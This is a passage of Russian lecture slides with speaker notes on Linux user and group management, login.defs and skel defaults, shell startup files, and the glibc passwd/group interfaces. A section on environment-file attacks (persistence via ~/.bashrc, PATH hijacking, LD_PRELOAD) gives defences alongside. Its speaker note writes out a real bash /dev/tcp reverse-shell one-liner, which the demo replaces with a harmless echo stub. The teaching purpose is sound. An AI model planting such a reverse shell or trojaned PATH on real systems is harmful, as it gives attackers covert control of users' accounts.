интерактивные скрипты-обёртки <code>useradd</code> / <code>groupadd</code> с 
политикой, настраиваемой в <DebianMan p="adduser.conf(5)" />. 
<code>useradd</code> остаётся основой для скриптов и автоматизации.
</div>
</div>

<Refs ids="man-useradd man-usermod man-userdel man-adduser" />

<!--
CRUD как рамка: создание, чтение (уже пройдено – getent/id и файлы учётных записей),
изменение, удаление. Ключевой инструмент – утилиты пакета passwd (исходный пакет shadow): правят текстовые базы
согласованно, с блокировкой (passwd.lock и т. п.), не позволяя двум редакторам
испортить файл. По таблице: useradd заводит запись (с -m – домашняя директория и skel), usermod
правит, userdel удаляет (с -r – вместе с домашней директорией). Отдельно подчёркиваем две вещи.
Первая – классическая ошибка: usermod -G без -a перезаписывает список вторичных
групп, и администратор нечаянно выкидывает пользователя, например, из sudo; правильно
usermod -aG. Вторая – в Debian/Ubuntu поверх низкоуровневых утилит есть adduser/addgroup:
интерактивные обёртки с политикой в adduser.conf, их рекомендуют для ручного
заведения людей, тогда как useradd – для автоматизации.
-->

---

# Группы: создание, изменение, удаление

<div>

Управление группами также реализовано утилитами пакета **passwd**.
Важно различать **первичную** группу (поле 4 `/etc/passwd`, одна на пользователя) и **вторичные** (список членов в `/etc/group`,
раздел 2.3).

</div>

<div class="t-table text-xs mt-2">

| Команда | Действие | Ключевые опции |
|---|---|---|
| <Man p="groupadd(8)" /> | создать группу | `-g GID` задать идентификатор<br/>`-r` системная группа (GID < `GID_MIN`) |
| <Man p="groupmod(8)" /> | изменить группу | `-n` переименовать<br/>`-g` сменить GID |
| <Man p="groupdel(8)" /> | удалить группу | нельзя удалить **первичную** группу существующего пользователя |
| <Man p="gpasswd(1)" /> | членство и управление | `-a`/`-d` добавить/убрать члена<br/>`-A` назначить администраторов<br/>`-M` задать весь список членов |

</div>

<div class="grid grid-cols-2 gap-3 mt-3 text-xs">
<div class="p-2 border-l-4 border-amber-500 bg-amber-500/10">
<b>Первичная vs вторичная:</b> первичная группа изменяется с помощью <code>usermod -g</code> 
(запись в <code>/etc/passwd</code>), членство во вторичной группе – <code>gpasswd -a</code> 
или <code>usermod -aG</code> (запись в <code>/etc/group</code>); первичная группа
<b>сеанса</b> – <Man p="newgrp(1)" /> (раздел 3.4).
</div>
<div class="p-2 border-l-4 border-sky-500 bg-sky-500/10">
<b>UPG (User Private Group):</b> при <code>USERGROUPS_ENAB yes</code> (раздел 4.2)
<code>useradd</code> заводит для каждого пользователя одноимённую первичную группу,
а <code>userdel</code> удаляет её вместе с записью. Этот подход применяется по умолчанию в
Debian/Ubuntu.
</div>
</div>

<Refs ids="man-groupadd man-groupmod man-groupdel man-gpasswd" />

<!--
Группы – те же CRUD-утилиты. Красная нить: различать первичную группу (одна,
хранится в 4-м поле /etc/passwd) и вторичные (членство – в /etc/group). groupadd/mod/del
создают, переименовывают, удаляют; groupdel защищён – не даст удалить первичную группу
живого пользователя. gpasswd заведует членством и администраторами группы, а также
паролем группы (раздел 3.4). Два акцента: как и чем меняется первичное против вторичного
членства (usermod -g против gpasswd -a / usermod -aG; newgrp меняет первичную группу
только текущего сеанса); и схема UPG – при USERGROUPS_ENAB yes каждому пользователю
заводится своя одноимённая группа, это умолчание Ubuntu, к нему вернёмся в демо 07.
-->

---
layout: section
---

# 4. Управление пользователями

<SectionTOC prefix="4" :current="2" :items="[
  'Создание, изменение и удаление записей',
  'Умолчания для новых учётных записей',
  'Окружение пользователя',
]" />

---

# `login.defs`: умолчания для новых записей

<div>

<Man p="login.defs(5)" /> задаёт общесистемные умолчания для **создаваемых** записей. В одном файле собраны параметры, формирующие саму учётную запись, и параметры парольной политики (`PASS_*`, `ENCRYPT_METHOD` – старение и хеширование, раздел 3).

</div>

<div class="grid grid-cols-[1.5fr_1fr] gap-4 items-start mt-2">
<div>

<div class="t-table text-xs">

| Параметр | Назначение |
|---|---|
| `UID_MIN` / `UID_MAX` | диапазон UID обычных пользователей (1000–60000); системным (`-r`) – ниже |
| `GID_MIN` / `GID_MAX` | то же для GID групп |
| `HOME_MODE` | права новой домашней директории (Ubuntu `0750`) |
| `USERGROUPS_ENAB` | `yes` → одноимённая первичная группа (UPG) |
| `PASS_MAX_DAYS` · `PASS_MIN_DAYS` · `PASS_WARN_AGE` | устаревание пароля (раздел 3) |
| `ENCRYPT_METHOD` | алгоритм хеширования (`YESCRYPT`, раздел 3) |
| `SUB_UID_*` · `SUB_GID_*` | subordinate-id (`/etc/subuid`) для user namespaces |

</div>

</div>
<div>

<TerminalCapture src="captures/07-user-defaults.txt" section="Умолчания login.defs" title="Ubuntu Server 26.04 · login.defs" fontSize="0.44rem">
  <TCallout :line="2" :col="17" :span="4" :n="1" />
  <TCallout :line="3" :col="17" :span="5" :rows="3" :n="2" />
  <TCallout :line="10" :col="16" :span="8" :n="3" />
  <TCallout :line="11" :col="17" :span="3" :n="4" />
</TerminalCapture>

<div class="text-xs opacity-70 mt-1 space-y-0.5">
<div><span class="co-ball">1</span> права домашней директории – <code>0750</code></div>
<div><span class="co-ball">2</span> устаревание пароля (раздел 3)</div>
<div><span class="co-ball">3</span> алгоритм хеширования – <code>YESCRYPT</code> (раздел 3)</div>
<div><span class="co-ball">4</span> UPG включена по умолчанию</div>
</div>

</div>
</div>

<Refs ids="man-logindefs debian-policy" />

<!--
login.defs – «политика по умолчанию» для создаваемых записей. Один файл собирает
и параметры, формирующие саму запись, и параметры парольной политики (PASS_* и
ENCRYPT_METHOD – старение и хеширование, подробно разобраны в разделе 3). По таблице:
диапазоны UID_MIN/UID_MAX и GID_MIN/GID_MAX отделяют «людей» от системных записей
(ниже UID_MIN – для -r); HOME_MODE задаёт права новой домашней директории (в Ubuntu
ужесточён до 0750 – чужую директорию не прочитать; раньше было 0755), а если он не
задан – применяется UMASK; USERGROUPS_ENAB yes включает схему UPG; PASS_* и
ENCRYPT_METHOD – парольная политика; SUB_UID/SUB_GID – диапазоны для user namespaces
(rootless-контейнеры). На терминале – реальные значения сервера 26.04.
-->

---

# Собственные умолчания `useradd` и каталог-шаблон `skel`

<div>

Часть значений по умолчанию хранится не в `login.defs`, а в `/etc/default/useradd` – их
использует утилита `useradd`. В частности, в этом файле задаётся **оболочка по умолчанию** и
**каталог-шаблон** `SKEL`. Управление значениями по умолчанию возможно путём редактирования
конфигурационного файла или с помощью `useradd -D`.

</div>

<div class="grid grid-cols-2 gap-4 items-start mt-2">
<div class="text-xs">

<p class="!mt-0 !mb-1">Каталог-шаблон копируется в домашнюю директорию при создании (<code>useradd -m</code>):</p>

- **`SKEL=/etc/skel`** – локальный шаблон администратора (`.bashrc`, `.profile`,
  `.bash_logout`);
- **`USRSKEL=/usr/etc/skel`** – поставляемый дистрибутивом шаблон
  (в духе разделения `/usr` ↔ `/etc`); оба каталога объединяются.

<div class="mt-1 px-2 py-1 border-l-4 border-amber-500 bg-amber-500/10">
<b>Оболочка по умолчанию – <code>/bin/sh</code>, не <code>bash</code>.</b> Если не указать
<code>-s</code> (и не воспользоваться <code>adduser</code>), новый пользователь получит
<code>/bin/sh</code> (в Ubuntu – <code>dash</code>).
</div>

<div class="mt-1 px-2 py-1 border-l-4 border-red-500 bg-red-500/10 text-red-700">
<b>skel – чувствительное место:</b> подмена файла = закладка во все новые домашние
директории (раздел 4.3).
</div>

</div>
<div>

<TerminalCapture src="captures/07-user-defaults.txt" section="Умолчания useradd" title="Ubuntu Server 26.04 · useradd -D" fontSize="0.4rem">
  <TCallout :line="7" :col="7" :span="7" :n="1" />
  <TCallout :line="8" :col="6" :span="9" :n="2" badge="tr" />
  <TCallout :line="9" :col="9" :span="13" :n="3" />
</TerminalCapture>

<div class="text-xs opacity-70 mt-1">
<span class="co-ball">1</span> оболочка по умолчанию ·
<span class="co-ball">2</span> локальный шаблон ·
<span class="co-ball">3</span> шаблон дистрибутива
</div>

<TerminalCapture src="captures/07-user-defaults.txt" section="Содержимое skel" title="demo 07 · содержимое шаблонов" fontSize="0.4rem" class="mt-2">
  <TCallout :line="4" :col="14" :span="14" :n="4" />
</TerminalCapture>

<div class="text-xs opacity-70 mt-1">
<span class="co-ball">4</span> файл только из шаблона дистрибутива – попадёт в каждую новую директорию
</div>

</div>
</div>

<Refs ids="man-useradd shadow-maint" />

<!--
Второй источник умолчаний – /etc/default/useradd, его показывает useradd -D. Два
практически важных пункта. Первый: SHELL=/bin/sh – то есть «голый» useradd без -s
создаёт пользователя с /bin/sh (в Ubuntu это dash), а не bash; привычный bash даёт
adduser или явный -s. Второй: SKEL и новый USRSKEL. При useradd -m содержимое
каталога-шаблона копируется в новую домашнюю директорию. Исторически это /etc/skel; к нему
добавлен /usr/etc/skel для шаблонов, поставляемых дистрибутивом (логика разделения
неизменяемого /usr и настраиваемого /etc), и оба объединяются. Отсюда прямое следствие
для безопасности: skel тиражируется во все новые домашние каталоги, поэтому закладка в
нём – это закладка у всех будущих пользователей; это мост к разделу про окружение.
-->

---

# Демо 07: создание со значениями по умолчанию

<div class="grid grid-cols-[1fr_1.25fr] gap-4 mt-2 items-start">
<div>

<TerminalCapture src="captures/07-user-defaults.txt" section="Создание пользователя" title="demo 07 · useradd -m ossec-demo1" fontSize="0.44rem">
  <TCallout :line="3" :col="15" :span="9" :n="1" />
  <TCallout :line="5" :col="15" :span="4" :n="2" />
  <TCallout :line="7" :col="1" :span="10" :n="3" />
  <TCallout :line="9" :col="22" :span="14" :n="4" />
  <TCallout :line="11" :col="13" :span="1" :n="5" />
</TerminalCapture>

<TerminalCapture src="captures/07-user-defaults.txt" section="Создание группы" title="demo 07 · groupadd" fontSize="0.44rem" class="mt-2">
  <TCallout :line="3" :col="14" :span="4" :n="6" />
</TerminalCapture>

</div>
<div>

<div class="p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1">
<div><span class="co-ball">1</span> UID и GID – первые свободные, начиная с <code>UID_MIN</code> = <code>GID_MIN</code> = <code>1000</code></div>
<div><span class="co-ball">2</span> заведена одноимённая первичная группа (UPG)</div>
<div><span class="co-ball">3</span> домашняя директория – <code>0750</code> (<code>HOME_MODE</code>)</div>
<div><span class="co-ball">4</span> файл <code>.ossec_profile</code> – из <code>/usr/etc/skel</code>: домашняя директория есть <b>объединение</b> <code>/etc/skel</code> и <code>/usr/etc/skel</code> (остальные три файла – из <code>/etc/skel</code>)</div>
<div><span class="co-ball">5</span> поле пароля – <code>!</code>: запись создана <b>заблокированной</b></div>
<div><span class="co-ball">6</span> отдельная группа получает GID <code>1002</code></div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
<b>Вывод:</b> одна команда без опций применила сразу несколько умолчаний
(<code>login.defs</code> и <code>/etc/default/useradd</code>), а домашняя директория
собрана объединением обоих каталогов-шаблонов. Запись создана без пароля – до
<code>passwd</code>/<code>chpasswd</code> вход по паролю невозможен.
</div>

</v-click>

</div>
</div>

<SrcRef>
См. <code>demos/07-user-defaults.sh</code>.
</SrcRef>

<!--
Демо показывает умолчания в действии. useradd -m ossec-demo1 без единой опции: useradd
выбирает первый свободный UID/GID начиная с UID_MIN (здесь 1001); USERGROUPS_ENAB yes заводит одноимённую
первичную группу; домашняя директория создана с правами 0750 (HOME_MODE) и заполнена
объединением обоих шаблонов – файл .ossec_profile пришёл из /usr/etc/skel, остальные три
dotfile из /etc/skel (при совпадении имён побеждает /etc/skel); поле пароля в shadow –
«!», то есть запись заблокирована, войти нельзя, пока админ не задаст пароль
(passwd/chpasswd). Отдельная группа groupadd получает следующий свободный GID. Главная
мысль: «пустая» команда на деле несёт политику – значения по умолчанию определяют
свойства записи, и их стоит осознанно настраивать.
-->

---

# Демо 08: изменение умолчаний

<div class="grid grid-cols-[1fr_1.15fr] gap-4 mt-2 items-start">
<div>

<TerminalCapture src="captures/08-change-defaults.txt" section="До" title="demo 08 · до: стоковые умолчания" fontSize="0.46rem">
  <TCallout :line="3" :col="44" :span="7" :n="1" />
  <TCallout :line="5" :col="1" :span="10" :n="2" />
</TerminalCapture>

<TerminalCapture src="captures/08-change-defaults.txt" section="После" title="demo 08 · после: изменены умолчания" fontSize="0.46rem" class="mt-2">
  <TCallout :line="7" :col="44" :span="9" :n="3" />
  <TCallout :line="9" :col="1" :span="10" :n="4" />
  <TCallout :line="11" :col="31" :span="2" :n="5" />
</TerminalCapture>

</div>
<div>

<div class="p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1">
<div><span class="co-ball">1</span> оболочка <code>demo1</code> – <code>/bin/sh</code> (умолчание)</div>
<div><span class="co-ball">2</span> домашняя директория <code>demo1</code> – <code>0750</code></div>
<div><span class="co-ball">3</span> у <code>demo2</code> – уже <code>/bin/bash</code> (изменили <code>SHELL</code>)</div>
<div><span class="co-ball">4</span> домашняя директория <code>demo2</code> – <code>0700</code> (изменили <code>HOME_MODE</code>)</div>
<div><span class="co-ball">5</span> поле <code>inactive</code> в <code>shadow</code> = <code>30</code> – следствие <code>useradd -D -f 30</code></div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
<b>Вывод:</b> <code>useradd -m</code> создаёт разные учётные записи в случае изменения
<b>значений по умолчанию</b>. Значения по умолчанию определяют политику создания УЗ:
некорректные настройки незаметно распространяются на все будущие записи.
</div>

</v-click>

</div>
</div>

<SrcRef>
См. <code>demos/08-change-defaults.sh</code>.
</SrcRef>

<!--
Демо-контраст: до и после изменения умолчаний. Слева – demo1, созданный на стоковых
значениях: оболочка /bin/sh, домашняя директория 0750. Затем меняем умолчания: useradd -D -s /bin/bash -f 30
правит /etc/default/useradd, а sed – HOME_MODE в login.defs на 0700. Справа – demo2,
созданный той же командой useradd -m: теперь оболочка /bin/bash, домашняя директория 0700, а поле inactive
в shadow равно 30 (следствие -f 30). Вывод, важный для защиты: умолчание – это тихая
политика. Ослабив его один раз (например, HOME_MODE 0755 или слабый ENCRYPT_METHOD),
администратор распространит ослабление на все записи, которые будут созданы потом.
-->

---
layout: section
---

# 4. Управление пользователями

<SectionTOC prefix="4" :current="3" :items="[
  'Создание, изменение и удаление записей',
  'Умолчания для новых учётных записей',
  'Окружение пользователя',
]" />

---

# Окружение пользователя

<div>

**Окружение** учётной записи формируется двумя независимыми механизмами: PAM
устанавливает переменные для всего сеанса входа ещё **до** запуска оболочки, 
а оболочка при запуске исполняет свои стартовые файлы.  Важно различать эти 
механизмы, а также различать **login**-оболочку (вход в систему, `ssh`, `su -`) и 
**интерактивную не-login** (терминал в уже открытом сеансе).

</div>

<div class="t-table text-xs mt-2">

| Файл | Кто и когда читает | Назначение |
|---|---|---|
| `/etc/environment` | PAM-модуль <Man p="pam_env(8)" /> при входе (`login`, `ssh`, `su -`) – **не оболочка** | системные переменные (`PATH`, `LANG`); только `КЛЮЧ=значение`, подстановки не выполняются |
| `/etc/profile` + `/etc/profile.d/*.sh` | любая **login**-оболочка (sh-совместимая) | общесистемная инициализация входа; Ubuntu из этого скрипта запускает исполнение `/etc/bash.bashrc` |
| `/etc/bash.bashrc` | любая **интерактивная** bash-оболочка | общесистемные настройки bash (приглашение, алиасы) |
| `~/.bash_profile`<br/>`~/.bash_login`<br/>`~/.profile` | **login**-оболочка пользователя (bash берёт первый существующий) | личная инициализация входа; Ubuntu из `~/.profile` запускает исполнение `~/.bashrc` |
| `~/.bashrc` | каждая **интерактивная не-login** bash-оболочка | личные алиасы, функции, приглашение, `PATH` |
| `~/.bash_logout` | при выходе из login-оболочки | очистка сеанса |

</div>

<Refs ids="man-bash man-pam-env man-environ" />

<!--
Ключевое различие, которое студенты часто путают. Во-первых, два независимых слоя:
pam_env читает /etc/environment и выставляет переменные на весь PAM-сеанс ещё до запуска
оболочки (поэтому /etc/environment – не скрипт: только КЛЮЧ=значение, без подстановок),
а оболочка отдельно исполняет свои стартовые файлы. Во-вторых, тип оболочки: login-оболочка
(вход на консоль, ssh, su -) читает /etc/profile и затем первый существующий из
~/.bash_profile, ~/.bash_login, ~/.profile; интерактивная не-login (новый терминал в
графическом сеансе, su без дефиса) – /etc/bash.bashrc и ~/.bashrc. В Ubuntu цепочки
связаны: /etc/profile подключает /etc/bash.bashrc, а ~/.profile подключает ~/.bashrc,
поэтому на практике ~/.bashrc выполняется почти всегда – это и делает его излюбленной
целью. Источник порядка – раздел INVOCATION в bash(1).
-->

---

# Атаки через файлы окружения

<div>

Стартовые файлы **исполняются как код** при каждом входе или запуске оболочки.
Как следствие, к скриптам настройки окружения необходимо применять подход, аналогичный 
сформулированному в разделе 2.2 («запись в `/etc/passwd` = root»): **право
записи в стартовый файл = исполнение кода от имени его владельца**.

Манипуляция с файлами окружения может использоваться для так называемого
закрепления (persistence, <MitreAttack t="T1546.004" />) и повышения привилегий.

</div>

<div class="grid grid-cols-2 gap-3 mt-2 text-xs">
<div>
<b class="text-red-600">Векторы атак</b>
<div class="mt-1 space-y-1">
<div>• <code>~/.bashrc</code>, <code>~/.profile</code>: код исполняется от имени пользователя при каждом сеансе; если жертва – root, также повышение привилегий</div>
<div>• <code>/etc/profile</code>, <code>/etc/profile.d/*.sh</code>, <code>/etc/bash.bashrc</code>: код исполняется у <b>всех</b> пользователей</div>
<div>• <code>/etc/skel</code>: попадает в <b>каждую новую</b> учётную запись (раздел 4.2)</div>
<div>• подмена <code>PATH</code> в <code>~/.bashrc</code> + доступный на запись каталог в начале <code>PATH</code>: троянские <code>sudo</code>, <code>ls</code> (кража пароля)</div>
<div>• <code>LD_PRELOAD</code> / <code>LD_LIBRARY_PATH</code>: подмена разделяемых библиотек</div>
</div>
</div>
<div>
<b class="text-teal-700">Защита</b>
<div class="mt-1 space-y-1">
<div>• строгие права на домашнюю директорию (<code>HOME_MODE 0750</code>/<code>0700</code>, раздел 4.2) – чужой <code>~/.bashrc</code> недоступен на запись</div>
<div>• контроль целостности стартовых файлов (<Man p="auditd(8)" />, <a href="https://aide.github.io/" target="_blank" rel="noreferrer">AIDE</a>), сигнал – изменение с последующим необычным процессом при входе</div>
<div>• проверять <code>/etc/skel</code> и системные профили при аудите</div>
<div>• не ставить доступные на запись каталоги и <code>.</code> в начало <code>PATH</code></div>
</div>
</div>
</div>

<Refs ids="mitre-shell-config man-bash man-pam-env" />

<!--
Это кульминация раздела и сквозной идеи лекции. Раз стартовые файлы исполняются как код,
право записи в них эквивалентно исполнению от имени владельца – ровно как запись в
/etc/passwd эквивалентна правам root (раздел 2.2). Отсюда persistence и, если владелец
привилегирован, escalation; техника занесена в MITRE ATT&CK как T1546.004 (Event Triggered
Execution: Unix Shell Configuration Modification), тактики Persistence и Privilege Escalation.
Векторы: пользовательские dotfiles при небрежных правах домашней директории (код от имени пользователя;
если это root – закрепление в системе); системные профили, которые пишет root (одна правка
бьёт по всем); /etc/skel (во все будущие записи); подмена PATH (троянский sudo/ls, в том
числе для кражи пароля); LD_PRELOAD/LD_LIBRARY_PATH для подмены библиотек. Защита зеркальна:
строгие права на домашнюю директорию (возврат к HOME_MODE из 4.2), контроль целостности (auditd/AIDE),
аккуратный PATH без . и записываемых каталогов в начале, аудит skel и системных профилей.
Детали детектирования – по странице техники MITRE. Демонстрация – на следующих слайдах.
-->

---

# Демо 09: подмена `~/.bashrc`

<div class="grid grid-cols-[1.3fr_1fr] gap-4 mt-2 items-start">
<div>

<TerminalCapture src="captures/09-environment-files.txt" section="Атакующий" title="терминал атакующего" fontSize="0.46rem">
  <TCallout :line="6" :col="7" :span="71" :n="1" />
  <TCallout :line="7" :col="1" :span="36" :n="2" />
</TerminalCapture>

<TerminalCapture src="captures/09-environment-files.txt" section="Жертва" title="терминал жертвы" fontSize="0.46rem" class="mt-2">
  <TCallout :line="3" :col="1" :span="71" :n="3" />
  <TCallout :line="4" :col="1" :span="31" :n="4" />
</TerminalCapture>

</div>
<div>

<div class="p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1">
<div><span class="co-ball">1</span> атакующий внедрил в чужой <code>~/.bashrc</code> мнимый <b>reverse shell</b> (здесь – <code>echo</code>-заглушка: сеть не используется)</div>
<div><span class="co-ball">2</span> и дописал подмену <code>PATH</code> – свой каталог в начало</div>
<div><span class="co-ball">3</span> обычный сеанс жертвы исполнил внедрённый код – <b>от её имени</b></div>
<div><span class="co-ball">4</span> вызов <code>id</code> ушёл в подставной каталог – команда перехвачена</div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
<b>Вывод:</b> право записи в <code>~/.bashrc</code> равносильно исполнению кода от имени
владельца при каждом сеансе – как запись в <code>/etc/passwd</code> равносильна правам root
(раздел 2.2). Доступ к файлам настройки окружения должен быть строго ограничен.
</div>

</v-click>

</div>
</div>

<SrcRef>
См. <code>demos/09-environment-files.sh</code>. Нагрузки учебные: мнимый reverse shell
(<code>echo</code>-заглушка вместо <code>bash</code>&nbsp;<code>/dev/tcp</code>) и троянский
<code>id</code>, печатающий баннер перед настоящим выводом.
</SrcRef>

<!--
Демо-подтверждение атаки T1546.004 на безопасном примере, в двух терминалах. Слева,
«терминал атакующего»: имея доступ на запись в ~/.bashrc жертвы, атакующий внедряет мнимый
обратный shell. В реальной атаке это была бы однострочная конструкция bash -i >& /dev/tcp/
<ip>/<port> 0>&1; здесь вместо неё – безобидный echo, печатающий памятку о «подключении»,
так что никакого сетевого соединения не происходит. Тем же доступом он подменяет PATH,
поставив свой каталог ~/.local/bin в начало, а в нём – троянский id. Справа, «терминал
жертвы»: обычный интерактивный сеанс (bash -i) исполняет ~/.bashrc – и памятка reverse
shell печатается от имени жертвы (значит, исполнился чужой код), а вызов id резолвится в
подставной бинарник (command -v показывает путь в домашней директории), баннер подтверждает
перехват, после чего для правдоподобия вызывается настоящий id. Нагрузки намеренно
безвредны. Главный тезис, замыкающий раздел и перекликающийся с разделом 2.2: контроль над
стартовым файлом = код от имени владельца, поэтому строгие права на домашние директории
(HOME_MODE) – не косметика, а граница безопасности.
-->

---
layout: section
---

# 5. Идентификация и аутентификация в приложениях

<SectionTOC prefix="5" :current="1" :items="[
  'Чтение учётных записей: passwd и group',
  'Чтение теневых файлов: shadow и gshadow',
  'Запрос и проверка пароля: getpass и crypt',
  'Примеры: утилиты login и passwd',
]" />

<!--
Разделы 2–4 описывали учётные базы со стороны администратора: файлы, их формат и команды
управления. Этот раздел меняет точку зрения на программистскую: как те же данные читает
приложение. Стандартная библиотека C предоставляет устоявшийся интерфейс (описан у
Керриска в главе 8), поверх которого построены и системные утилиты – ls, id, su, login.
План: структуры и функции чтения passwd и group, затем shadow, затем запрос и проверка
пароля, и в завершение – как всё это собрано в классических утилитах login и passwd.
-->

---

# Чтение базы пользователей: `struct passwd`

<div>

Выполняющие идентификацию и аутентификацию приложения не осуществляют
чтение файлов паролей самостоятельно: стандартная библиотека языка C
<code>libc</code> предоставляет программный интерфейс и специальные структуры.
В частности, записи <code>/etc/passwd</code> представляются структурой 
<code>struct passwd</code> из заголовочного файла <code>&lt;pwd.h&gt;</code>.

</div>

<div class="grid grid-cols-[1.05fr_1fr] gap-4 mt-2 items-start">
<div>

<CodeSnippet src="snippets/pwd-struct.h" title="pwd.h" tag="glibc 2.43">
  <TCallout :line="5" :col="3" :span="16" :n="2" />
</CodeSnippet>

</div>
<div>

<FieldRecord size="0.72rem" legendSize="0.72rem" :cols="1"
  :fields="['bob', { t: 'x', hot: true }, '1001', '1001', '', '/home/bob', '/bin/bash']"
  :legend="[
    '`pw_name` – имя пользователя',
    { t: '`pw_passwd` – признак наличия пароля `&quot;x&quot;`', hot: true },
    '`pw_uid` – идентификатор пользователя (`uid_t`)',
    '`pw_gid` – идентификатор первичной группы (`gid_t`)',
    '`pw_gecos` – комментарий (здесь пусто)',
    '`pw_dir` – домашний каталог',
    '`pw_shell` – оболочка',
  ]"
/>

</div>
</div>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<span class="co-ball">2</span> В поле <code>pw_passwd</code> приложение увидит лишь
признак <code>"x"</code>: хеш пароля вынесен в <code>/etc/shadow</code> – представлен структурой
<code>struct spwd</code>, возвращаемой функцией <code>getspnam</code> (раздел 5.2).
</div>

<div class="text-xs opacity-70 mt-2">
glibc 2.43: <a href="https://sourceware.org/git/?p=glibc.git;a=blob;f=nss/pwd.h;hb=glibc-2.43#l49">nss/pwd.h#l49</a>
(устанавливается как <code>/usr/include/pwd.h</code>).
</div>

<Refs ids="man-getpwnam man-passwd glibc-source kerrisk-tlpi" />

<!--
Переход от файла к программному интерфейсу. Слева – дословное определение struct passwd
из glibc 2.43: семь полей, и их порядок в точности повторяет порядок семи полей строки
/etc/passwd (раздел 2.2). Справа – знакомая строка bob, разложенная по полям структуры:
имя, признак пароля, UID, GID первичной группы, GECOS, домашний каталог, оболочка.
Числовые поля уже преобразованы к uid_t/gid_t – приложению не нужно разбирать текст.
Единственное «пустое» место – pw_passwd: со времён выделения shadow (раздел 3) здесь
хранится лишь «x», и это мостик к struct spwd. Комментарий в самой glibc прямо говорит:
hashed passphrase, if shadow database not in use.
-->

---

# Чтение базы пользователей: функции `getpw*`

<div class="grid grid-cols-2 gap-x-4 mt-1 items-start">
<div>

**Поиск одной записи** – по имени пользователя или UID:

<CodeSnippet src="snippets/pwd-lookup.h" title="pwd.h" tag="glibc 2.43" />

</div>
<div>

**Перебор всех записей** – последовательное чтение базы:

<CodeSnippet src="snippets/pwd-enum.h" title="pwd.h" tag="glibc 2.43" />

</div>
<div class="mt-2 text-xs">

- <Man p="getpwnam(3)" /> – запись с заданным именем пользователя;
- <Man p="getpwuid(3)" /> – запись с заданным UID;
- результат – указатель на **статический буфер** (следующий вызов
  перезапишет его) или `NULL`, если записи нет.

</div>
<div class="mt-2 text-xs">

- <Man p="getpwent(3)" /> – очередная запись; при первом вызове открывает базу, в конце возвращает `NULL`;
- `setpwent` – перемотка на начало;
- `endpwent` – закрыть базу по окончании работы.

</div>
</div>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
Для многопоточных программ предусмотрены <b>реентерабельные варианты</b>
<code>getpwnam_r</code>, <code>getpwuid_r</code> и др.: отличие в том, что результат
помещается не в общий статический буфер, а в структуру и буфер строк, переданные
вызывающим, – параллельные вызовы не затирают результаты друг друга.
</div>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
На самом деле функции выполняют поиск в <b>базе учётных записей</b>: glibc направляет запрос к
NSS (<code>/etc/nsswitch.conf</code>) – источником может быть не только файл 
<code>/etc/passwd</code> (см. раздел 6).
</div>

<Refs ids="man-getpwnam man-getpwent glibc-source kerrisk-tlpi" />

<!--
Два режима доступа. Точечный поиск: getpwnam – главный инструмент программ входа (от
имени к записи), getpwuid – обратное преобразование UID в имя, им пользуется ls -l,
получив UID владельца от stat(2). Оба возвращают указатель на статическую структуру:
повторный вызов её перезапишет – классическая ловушка; потокобезопасные версии с
суффиксом _r принимают буфер вызывающего. Перебор: триада setpwent/getpwent/endpwent –
курсор по базе; цикл до NULL. Важная оговорка: это интерфейс к базе, а не к файлу –
через NSS те же вызовы прозрачно обслуживают LDAP/NIS, поэтому правильный способ
прочитать «всех пользователей» – именно getpwent, а не чтение /etc/passwd напрямую.
-->

---

# Чтение базы групп: `struct group`

<div>

Заданные в файле `/etc/group` (раздел 2.3) группы представляются экземплярами структуры 
`struct group` из заголовочного файла `<grp.h>`.

</div>

<div class="grid grid-cols-[1.05fr_1fr] gap-4 mt-2 items-start">
<div>

<CodeSnippet src="snippets/grp-struct.h" title="grp.h" tag="glibc 2.43">
  <TCallout :line="5" :col="5" :span="16" :n="2" />
  <TCallout :line="7" :col="5" :span="14" :n="4" />
</CodeSnippet>

</div>
<div>

<FieldRecord size="0.72rem" legendSize="0.72rem" :cols="1"
  :fields="['project', { t: 'x', hot: true }, '1010', 'bob,alice']"
  :legend="[
    '`gr_name` – название группы',
    { t: '`gr_passwd` – признак наличия пароля группы `&quot;x&quot;`', hot: true },
    '`gr_gid` – идентификатор группы (`gid_t`)',
    '`gr_mem` – имена членов группы (вторичное членство)',
  ]"
/>

</div>
</div>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<div><span class="co-ball">2</span> <code>gr_passwd</code> – как и в <code>passwd</code>, признак
<code>"x"</code>: пароль группы хранится в <code>/etc/gshadow</code> (раздел 3.4);
первичное членство здесь не отображается – оно задано полем <code>pw_gid</code> записи пользователя</div>
<div><span class="co-ball">4</span> список членов <code>bob,alice</code> становится
<b>массивом строк</b> <code>gr_mem</code>, завершённым указателем <code>NULL</code></div>
</div>

<div class="text-xs opacity-70 mt-2">
glibc 2.43: <a href="https://sourceware.org/git/?p=glibc.git;a=blob;f=nss/grp.h;hb=glibc-2.43#l42">nss/grp.h#l42</a>.
</div>

<Refs ids="man-getgrnam man-group glibc-source" />

<!--
Зеркальная картина для групп. Четыре поля строки /etc/group – четыре поля struct group.
Интересных места два. Первое: gr_mem – не строка с запятыми, а уже разобранный массив
указателей на имена, завершённый NULL; обход – простой цикл for до NULL, что мы и
используем в демо 10. Второе: gr_passwd повторяет судьбу pw_passwd – «x» и перенос
настоящего хеша в gshadow (разделы 3.2 и 3.4). Напоминаю разницу членств (раздел 2.1):
в gr_mem видны только вторичные члены; первичная группа пользователя задана его
записью passwd, и чтобы собрать полный состав группы, нужно просмотреть оба файла.
-->

---

# Чтение базы групп: функции `getgr*`

<div class="grid grid-cols-2 gap-x-4 mt-1 items-start">
<div>

**Поиск одной записи** – по названию или по GID:

<CodeSnippet src="snippets/grp-lookup.h" title="grp.h" tag="glibc 2.43" />

</div>
<div>

